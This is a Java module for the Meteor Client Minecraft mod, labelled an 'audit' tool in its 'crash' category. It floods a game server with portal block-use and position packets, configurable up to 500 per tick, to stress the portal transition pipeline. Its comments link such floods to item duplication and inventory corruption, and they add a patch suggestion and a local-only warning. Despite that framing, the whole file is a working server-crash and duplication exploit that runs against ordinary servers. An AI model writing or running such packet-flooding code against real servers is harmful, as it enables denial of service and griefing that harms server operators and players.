package com.example.addon.modules.crash;

import com.example.addon.AddonTemplate;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.packets.PacketEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.*;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.meteorclient.systems.modules.Modules;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.network.protocol.game.ServerboundMovePlayerPacket;
import net.minecraft.network.protocol.game.ServerboundUseItemOnPacket;
import net.minecraft.world.InteractionHand;
import net.minecraft.world.phys.BlockHitResult;
import net.minecraft.world.phys.HitResult;
import net.minecraft.world.phys.Vec3;

/**
 * AUDIT: Portal Interaction Spam
 *
 * Spams block-use packets on the portal block in the crosshair, and simultaneously
 * sends position packets INTO the portal. The portal transition system batches a
 * deferred dimension transfer per interaction; flooding it probes whether the
 * transition pipeline (initiate transfer, create player entity in dest world,
 * clean up source world entity) handles rapid concurrent requests safely.
 *
 * Unguarded rapid portal interactions have caused duplication and inventory
 * corruption in past Paper versions (items straddling both worlds during handoff).
 *
 * Patch signal: gate the portal transition initiation — only one pending transfer
 * per player at a time, and enforce a cooldown between transition re-attempts.
 *
 * Look at a nether portal, enable. Run against your OWN local server only.
 */
public class PortalSpam extends Module {
    private final SettingGroup sgGeneral = this.settings.getDefaultGroup();

    private final Setting<Integer> interactionsPerTick = sgGeneral.add(new IntSetting.Builder()
        .name("interactions-per-tick").description("Portal block-use packets per tick.")
        .defaultValue(50).range(1, 500).sliderRange(1, 200).build()
    );
    private final Setting<Boolean> moveInto = sgGeneral.add(new BoolSetting.Builder()
        .name("move-into").description("Also send a position packet into the portal each tick.")
        .defaultValue(true).build()
    );
    private final Setting<Boolean> autoDisable = sgGeneral.add(new BoolSetting.Builder()
        .name("auto-disable").description("Disable when kicked from the server.")
        .defaultValue(true).build()
    );
    private final Setting<Boolean> showStats = sgGeneral.add(new BoolSetting.Builder()
        .name("show-stats").description("Print tick + packet count on deactivate.")
        .defaultValue(true).build()
    );
    private final Setting<Boolean> autoMonitor = sgGeneral.add(new BoolSetting.Builder()
        .name("auto-monitor")
        .description("Auto-enable Server Health Monitor to track TPS impact while this module runs.")
        .defaultValue(true).build()
    );

    private final TestCadence cadence = new TestCadence(sgGeneral);
    private final PreStress preStress = new PreStress(sgGeneral);
    private final GracefulResponse gr = new GracefulResponse(sgGeneral);

    private int ticksActive = 0, packetsSent = 0;

    private int seq = 0;

    public PortalSpam() {
        super(AddonTemplate.CRASH_CATEGORY, "portal-spam",
            "Spams portal block-use packets + position packets into the portal. Tests portal transition pipeline under rapid re-initiation.");
    }

    @Override
    public void onActivate() {
        ticksActive = 0; packetsSent = 0; seq = 0;
        cadence.onActivate(); gr.onActivate(this); preStress.onActivate(this);
        if (autoMonitor.get()) {
            var shm = Modules.get().get(ServerHealthMonitor.class);
            if (shm != null && !shm.isActive()) shm.toggle();
        }
    }

    @EventHandler
    private void onTick(TickEvent.Pre event) {
        if (mc.player == null || mc.level == null) return;
        ticksActive++;
        gr.tick();
        if (!cadence.shouldFire()) return;
        if (!(mc.hitResult instanceof BlockHitResult hit) || hit.getType() == HitResult.Type.MISS) {
            warning("Look at a portal block.");
            return;
        }

        for (int i = 0; i < interactionsPerTick.get(); i++) {
            mc.player.connection.send(new ServerboundUseItemOnPacket(InteractionHand.MAIN_HAND, hit, seq++));
            packetsSent++;
        }

        if (moveInto.get()) {
            Vec3 center = Vec3.atCenterOf(hit.getBlockPos());
            mc.player.connection.send(new ServerboundMovePlayerPacket.Pos(
                center.x, center.y, center.z, false, false));
            packetsSent++;
        }
        gr.markFired();
        TestCadence.sendLegit(mc.player, cadence.legitRatio());
    }

    @Override
    public void onDeactivate() {
        if (showStats.get()) {
            info("Summary: %d ticks active, %d packets sent.", ticksActive, packetsSent);
            gr.report(l -> info("%s", l));
        }
        preStress.onDeactivate();
    }

    @EventHandler
    private void onReceivePacket(PacketEvent.Receive event) { gr.onReceive(event.packet); }

    @EventHandler
    private void onGameLeft(GameLeftEvent event) {
        gr.onKick();
        if (autoDisable.get() && isActive()) toggle();
    }
}
